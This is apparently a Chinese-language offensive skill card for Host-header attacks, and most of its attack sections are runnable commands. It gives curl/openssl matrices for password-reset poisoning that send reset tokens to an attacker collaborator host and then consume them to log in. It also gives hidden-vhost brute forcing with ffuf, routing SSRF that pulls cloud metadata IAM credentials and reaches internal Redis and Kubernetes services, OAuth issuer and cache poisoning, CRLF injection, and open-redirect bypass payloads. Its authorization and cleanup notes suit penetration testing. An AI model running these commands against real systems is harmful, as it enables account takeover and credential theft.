---
name: host-header-attacks
aliases: ["改Host头还是200", "重置链接域名能改吗", "找回密码链接投毒", "找没进DNS的内网站"]
description: >-
  Host / 转发头被信任时的工序卡。触发：密码重置、邀请、验证邮件里的链接域名可能跟着请求头走；
  `Host` 换成别的值仍 200（而不是 400/421）；反代按 Host 或 SNI 路由（nginx `server_name`、k8s ingress、
  IIS URL Rewrite）；响应里出现 `<base href>` / `Location:` / 绝对 URL；想找没进 DNS 的内网 vhost。
  产出：重置链接投毒是否可消费、vhost 差异清单、绝对 URL 注入的落地位置，全部带原始报文。
group: http
chain_stage: ② 互联网资产权限·路由信任
absorbed:
  - http-host-header-attacks
  - hunt-host-header
version: 1.0.0
---

# Host 头攻击（重置投毒 / vhost 绕过 / 绝对 URL 注入）

## 一、触发信号

- 邮件类接口：`/forgot-password`、`/api/password/reset`、`/invite`、`/verify`、`/activate`、`/webhook/register`。
- 响应体里有由请求头拼成的绝对 URL：`<base href="https://...">`、`<link rel="canonical">`、`og:url`、`Location:`、邮寄模板里的 `{{url}}`。
- `Host:` 换成 `localhost` / `127.0.0.1` / `admin` / `intranet` 后状态码或 body 长度变了（同一 IP 上的隐藏 vhost）。
- 同 IP 多站：直接 `IP:443` 访问返回默认站点证书，`openssl s_client` 的证书 CN 与目标域名不一致。
- 框架特征说明转发头被信任：Laravel/Symfony（`X-Forwarded-Host`）、Django `USE_X_FORWARDED_HOST`、Rails behind proxy、IIS + URL Rewrite（`X-Original-URL`）。
- 前端对 `Host` 做了校验（400/421），但 `X-Forwarded-Host` 一类的 override 头还会回显。

## 二、判据（四档）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `host-header-confirmed` | 三选一成立：① 重置/邀请请求把 token 打到 `<COLLAB>`，且该 token 在**真实域名**上实测改密/激活成功；② `Host: localhost` 或内部名返回**内部功能面**（后台菜单、内网 IP、调试页、健康详情），且与公开站 body 差异可复现；③ 绝对 URL 注入进 `Location` 或 `<script src>`，浏览器实测跳/加载到 `<COLLAB>` 并留下请求 | 注入的头名与原值、collaborator 命中时间、token 消费截图、vhost 响应 body 哈希 |
| `host-header-unverified` | 值在响应体/邮件模板里回显（`CPXxxxx.example.net` 出现在源码），但没有可用 token、没有可执行跳转、也没有独立验证点 | 回显位置 + 为什么不可用 |
| `host-header-hint` | `Host` 被严格校验（400/421），但某个 override 头引起响应变化；或 vhost 差异只体现在 `Content-Length`/`ETag` | 头名 + 差异字段 |
| `false-positive` | 回显是我自己的请求日志/调试 echo；差异来自 `Content-Encoding` 或 `Date`；前端 421 后无任何 override 生效；重置邮件根本没发出（收不到信 → 链接不落地 → 无法证明投毒）；`Host: <COLLAB>` 命中的是我自己的 DNS 探测而非邮件点击 | 排除原因（写明是哪一条） |

**硬门槛**：重置投毒必须**拿到 token 并在真域名消费成功**。只看到「邮件里链接带我的域名」不算——那可能是一封根本没发出去的信，也可能是模板占位符。

## 三、命令

### 3.0 打源站，不打 CDN

Host 头攻击在 CDN 前面经常被重写，判据会假阴性。先取源站 IP（`cdn-origin-trace`），
再用 `--resolve` 把域名钉到源站 IP 上测，SNI 保持真域名：

```bash
export T=<TARGET>; export OIP=<ORIGIN_IP>; export C=<COLLAB>; export R=$(openssl rand -hex 3)
curl -sS --resolve "$T:443:$OIP" -o /dev/null -w '%{http_code} %{size_download}B\n' "https://$T/?hx=$R"
```

### 3.1 Host 变体矩阵（一次跑完，看码/长度/跳转）

```bash
export T=<TARGET>; export C=<COLLAB>; export R=$(openssl rand -hex 3)
for h in "$C" "$T.$C" "$C.$T" "$T:@$C" "localhost" "127.0.0.1" "admin" "intranet" "internal" \
         "[::1]" "$T:8080" "$T." "LOCALHOST"; do
  printf '%-30s ' "[$h]"
  curl -sS --http1.1 -o /dev/null -m 10 \
    -w '%{http_code} %{size_download}B loc=%{redirect_url}\n' \
    -H "Host: $h" "https://$T/?hx=$R"
  sleep 1
done
```

读法：`size_download` 与 `localhost`/`admin` 一类明显不同 → 隐藏 vhost 候选，拿 body 哈希再确认。

### 3.2 override 头全家桶（前端校验 Host 时从这里过）

```bash
export T=<TARGET>; export C=<COLLAB>; export R=$(openssl rand -hex 3)
for h in "X-Forwarded-Host: $C" "X-Host: $C" "X-Forwarded-Server: $C" \
         "X-Original-Host: $C" "Forwarded: host=$C" "X-Forwarded-Prefix: $C" \
         "X-Original-URL: /forgot-password" "X-Rewrite-URL: /forgot-password"; do
  printf '%-38s ' "$h"
  curl -sS -o /tmp/oh.b -w '%{http_code} %{size_download}B ' -H "$h" "https://$T/?hx=$R"
  grep -c "$C" /tmp/oh.b
  sleep 1
done
```

### 3.3 绝对 URL 注入（请求行里带 scheme://host，RFC 7230 允许）

```bash
export T=<TARGET>; export C=<COLLAB>
printf 'GET http://%s/ HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n' "$C" "$T" \
  | openssl s_client -quiet -connect "$T:443" -servername "$T" 2>/dev/null | head -20
# 变体：只换 scheme 触发 https 判断
printf 'GET https://%s/ HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n' "$C" "$T" \
  | openssl s_client -quiet -connect "$T:443" -servername "$T" 2>/dev/null | head -20
```

### 3.4 重置投毒完整链路（判据只认这一条）

```bash
export T=<TARGET>; export C=<COLLAB>; export EM="<VICTIM_EMAIL_OR_SELF>"
curl -sS -o /dev/null -w 'reset:%{http_code}\n' -X POST "https://$T/forgot-password" \
  -H "Host: $C" -H "Content-Type: application/x-www-form-urlencoded" \
  --data "email=$EM&submit=1"
# 变体（application/json 接口）
curl -sS -o /dev/null -w 'reset-json:%{http_code}\n' -X POST "https://$T/api/password/reset" \
  -H "Host: $C" -H "Content-Type: application/json" --data "{\"email\":\"$EM\"}"
# 查 collector（collaborator 用 DNS+HTTP 双通道更稳）
#   A. 收到 GET /reset?token=... → 复制 token
#   B. 拿 token 打回真实域名，实测改密：
curl -sS -o /dev/null -w 'consume:%{http_code}\n' -X POST "https://$T/api/password/confirm" \
  -H "Content-Type: application/json" \
  --data "{\"token\":\"<TOKEN>\",\"password\":\"<NEWPASS>\"}"
curl -sS -o /dev/null -w 'login:%{http_code}\n' -X POST "https://$T/api/login" \
  -H "Content-Type: application/json" --data "{\"email\":\"$EM\",\"password\":\"<NEWPASS>\"}"
```

`consume:200` + `login:200` → `confirmed`。**只用自己能改回的账号**（自己的测试账号或客户给的授权账号）。

### 3.5 隐藏 vhost 爆破

```bash
export T=<TARGET>; export OIP=<ORIGIN_IP>
BASE=$(curl -sS -H "Host: $T" "https://$OIP/" | wc -c)
ffuf -u "https://$OIP/" -H "Host: FUZZ.$T" -w <VHOST_WORDLIST> \
     -fs "$BASE" -mc 200,301,302,401,403,500 -t 20 -rate 40
```

读法：`-fs` 剔掉默认站；剩下每个 body 长度都单独看过，别把 403 页当发现。

### 3.6 vhost 差异确认（避免只看状态码）

```bash
for h in "$T" "localhost" "admin.$T" "internal.$T"; do
  printf '%-22s ' "$h"
  curl -sS -H "Host: $h" "https://<ORIGIN_IP>/" | sha256sum | cut -c1-16
done
```

### 3.7 双 Host / 换行注入（前端取后者、后端取前者时）

```bash
export T=<TARGET>; export C=<COLLAB>
printf 'GET / HTTP/1.1\r\nHost: %s\r\nHost: %s\r\nConnection: close\r\n\r\n' "$T" "$C" \
  | openssl s_client -quiet -connect "$T:443" -servername "$T" 2>/dev/null | head -20
# CRLF 折叠（部分框架把 Host 值拼进 Location，\r\n 会断开）
curl -sS -D- -o /dev/null -H "Host: $T%0d%0aSet-Cookie:%20hx=1" "https://$T/" | head -15
```

### 补充：hunt-host-header 的可执行细节

**两种「Host 打内网」是不同机制，别混着试**

- **3A 路由型 SSRF**：代理按 `Host` 选上游。**路径放请求行、Host 指向内网目标**，`X-Original-URL` 在这里完全无关。

```bash
curl -s "https://<TARGET>/latest/meta-data/" -H "Host: 169.254.169.254"
curl -s "https://<TARGET>/latest/meta-data/iam/security-credentials/" -H "Host: 169.254.169.254"
curl -s "https://<TARGET>/computeMetadata/v1/" -H "Host: metadata.google.internal" -H "Metadata-Flavor: Google"
curl -s "https://<TARGET>/metadata/instance?api-version=2021-02-01" -H "Host: 169.254.169.254" -H "Metadata: true"
curl -s "https://<TARGET>/" -H "Host: localhost:6379"                                  # 代理后面的 Redis
curl -s "https://<TARGET>/" -H "Host: internal-admin.svc.cluster.local"                # k8s 内部服务
curl -s "https://<TARGET>/" -H "Host: <COLLAB>"                                        # 盲打：前端是否去解析我的域
```

- **3B 路径覆盖型（`X-Original-URL` / `X-Rewrite-URL`）**：Host 保持真值，覆盖的是**被边缘 ACL 拦掉的路径**（IIS/ASP.NET/Spring Cloud Gateway）：

```bash
curl -s "https://<TARGET>/" -H "Host: <TARGET>" -H "X-Original-URL: /admin"
curl -s "https://<TARGET>/" -H "Host: <TARGET>" -H "X-Rewrite-URL: /internal/metrics"
# 必须与直接 GET /admin（边缘 403）对比状态码与 body；一样就不是绕过
```

**OAuth / OIDC 的 issuer 投毒（比单个重置链接影响大得多）**

```bash
curl -s "https://<TARGET>/.well-known/openid-configuration" -H "X-Forwarded-Host: <COLLAB>" | grep -iE 'issuer|authorization_endpoint|token_endpoint|jwks_uri'
curl -s "https://<TARGET>/oauth/authorize?response_type=code&client_id=<APP>&redirect_uri=https://<TARGET>/cb" -H "Host: <COLLAB>" | grep -iE 'redirect|location|action='
```

回显被重指 ⇒ 整个流程（含 jwks）可指向攻击者；判据仍要**在攻击者域上真收到 code/token**。

**Host 解析歧义变体**（解析器按 `@`、`:`、尾点、大小写切分不同）：`<TARGET>:1@<COLLAB>`、`<TARGET>.<COLLAB>`、`<COLLAB>.<TARGET>`、`<TARGET>.`、双 `Host:` 头（有的栈读第二个）、`LOCALHOST` 大写。

**Host 型缓存投毒是「反射」不是 OOB**——期望的收集器回调来自后续步骤，不是投毒本身：

```bash
URL="https://<TARGET>/?cb=poison$RANDOM"
curl -s "$URL" -H "X-Forwarded-Host: canary.example" > /dev/null          # 投毒
curl -s "$URL" | grep -i canary                                           # 干净客户端仍见 = 投毒成功
curl -sI "$URL" | grep -iE 'cache-control|cf-cache-status|x-cache|age|via|vary'
```

判读：`Vary` 不含该头 ⇒ 未键控；`Age: 0` + 每次 `MISS` ⇒ 没有共享缓存，只能记 self-only 并降级。

**头部 fuzz 清单（Param Miner 思路，一次跑完看谁改了响应）**：`X-Forwarded-Host`、`X-Host`、`X-Forwarded-Server`、`X-HTTP-Host-Override`、`Forwarded`、`X-Original-URL`、`X-Rewrite-URL`、`X-Override-URL`、`X-Forwarded-Scheme`。

**两条硬性判据**：① 重置投毒必须读**自己测试账号收到的真邮件正文**（HTTP 响应回显域名不代表邮件链接被改）；② 应用若全用相对 URL，Host 注入没有影响——先确认绝对 URL 是由请求 Host 拼出来的。

### 补充：offensive-open-redirect 的可执行细节

> 源卡 `hermes-skills/security/offensive-open-redirect/SKILL.md`（16609 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Methodologies**

```python
import requests
from urllib.parse import urlparse

def test_open_redirect(target_url, redirect_param, payloads):
    for payload in payloads:
        test_url = f"{target_url}{redirect_param}={payload}"
        try:
            # Disable redirects to manually check
            response = requests.get(test_url, allow_redirects=False, timeout=10)
            if response.status_code in [301, 302, 303, 307, 308]:
                location = response.headers.get('Location', '')
                parsed = urlparse(location)
                if parsed.netloc and parsed.netloc not in target_domain:
```

**Bypass Techniques**

```mermaid
graph TD
    subgraph "Open Redirect Bypass Techniques"
    A[Validation Bypasses] --> B[Domain Spoofing]
    A --> C[Encoding Bypasses]
    A --> D[Protocol Confusion]
    A --> E[Path-Based Bypasses]
    A --> F[Special Character Abuse]

    B --> B1["target.com.attacker.com"]
    B --> B2["attacker.com?target.com"]

    C --> C1["URL Encoding: %68%74%74%70%73..."]
    C --> C2["Double Encoding"]

    D --> D1["javascript:alert(1)"]
```

**Mechanisms**

```mermaid
sequenceDiagram
    participant Victim
    participant TrustedSite
    participant AttackerSite

    Victim->>TrustedSite: Click malicious link<br/>trusted.com/redirect?url=evil.com
    Note over TrustedSite: Inadequate URL validation
    TrustedSite->>Victim: HTTP 302 Redirect to evil.com
    Victim->>AttackerSite: Automatic redirect
    AttackerSite->>Victim: Malicious content
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| token 打到 collaborator 且能消费 | 账号接管 | `password-reset-ato`、`account-takeover-chain` |
| 隐藏后台 vhost 可达 | 登录面转权限面 | `admin-panel-gate`、`bfla-vertical` |
| Host 决定后端路由 | 打内网 / 内网 vhost | `tunnel-c2`、`internal-pivot-scan` |
| Host 进了缓存键以外的地方 | 全站投毒 | `cache-poisoning` |
| 绝对 URL 注入进 `<script src>` | JS 劫持 → 会话外带 | `xss-to-admin` |
| 只有回显、无消费点 | 不升级，记 hint | `evidence-gate`（把判据降档） |

## 五、常见假阴性（这几条最容易判成"没有 Host 注入"）

1. **用 `curl -H "Host:"` 打 HTTP/2**：H2 用 `:authority` 伪头，`Host` 头被忽略。必须 `--http1.1`；H2 场景要改 `:authority`（Burp 或 h2 客户端）。
2. **打的是 CDN 而不是源站**：CDN 用自己的 Host 回源并重写，测试全被判「已修复」。先取源站 IP + `--resolve`。
3. **只改 `Host` 不改 SNI**：反代按 SNI 选后端/证书，SNI 不对就落到默认站，`Host` 白改。`openssl s_client` 里 `-servername` 必须跟目标一致。
4. **只测 `Host` 不测 override**：Laravel/Symfony/Django/IIS 系列优先 `X-Forwarded-Host`/`X-Original-URL`，`Host` 被校验也照样能投。
5. **重置接口有频控**：测 3 次回 429，看起来像「Host 被校验」。先查 `Retry-After`，错开 5 分钟再发，一轮只测一个头。
6. **邮件 5 分钟内没到就判死**：队列延迟、进垃圾箱、被 SPF 拦。等 15 分钟并核对 collector 有没有 DNS 命中；收不到信一律不下结论。
7. **把 collector 收到的 DNS 当命中**：`<COLLAB>` 的 DNS 可能是我自己探测触发的。只认带 token 的 HTTP 请求，并核对 UA 是邮件客户端/浏览器。
8. **只看状态码**：很多框架对任意 Host 都回 200，差异在 body/`Location`。用 body 哈希与 `redirect_url` 比。

## 六、清理与留痕

- 投毒发出的重置邮件：立刻把该请求的 token 作废（用掉一次或直接触发再次重置），别让真实用户点到。
- 改过的密码/邮箱当场改回，并记录改回时间；无法改回的写进交接单。
- vhost 爆破的 `ffuf` 输出存 `dump/vhost.json`，只保留差异项，丢弃默认 403 噪音。
- collector 命中日志只留 token 前缀 8 位 + 时间，token 明文用完即删。
- 若 Host 进过缓存 → 走 `cache-poisoning` §3.7 的 purge，并把窗口写进报告。
- 报告字段：注入头名 / 原值与投毒值 / 消费点 URL / 消费结果 / 源站 IP / 是否已清理。

## 七、与相邻卡的分工

- `password-reset-ato`：本卡只证「链接可被投毒」，账号接管的完整链路归那张。
- `admin-panel-gate`：vhost 打到后台入口后，登录闸门怎么过归那张。
- `cache-poisoning`：Host 若未进缓存键，投毒效果归缓存卡；本卡只证明 Host 被信任。
- `cdn-origin-trace`：找源站是前置条件，由它给 IP，本卡不重复做测绘。
- `http-smuggling`：走私可用于把 Host 送过后端校验，但协议错位归那张。
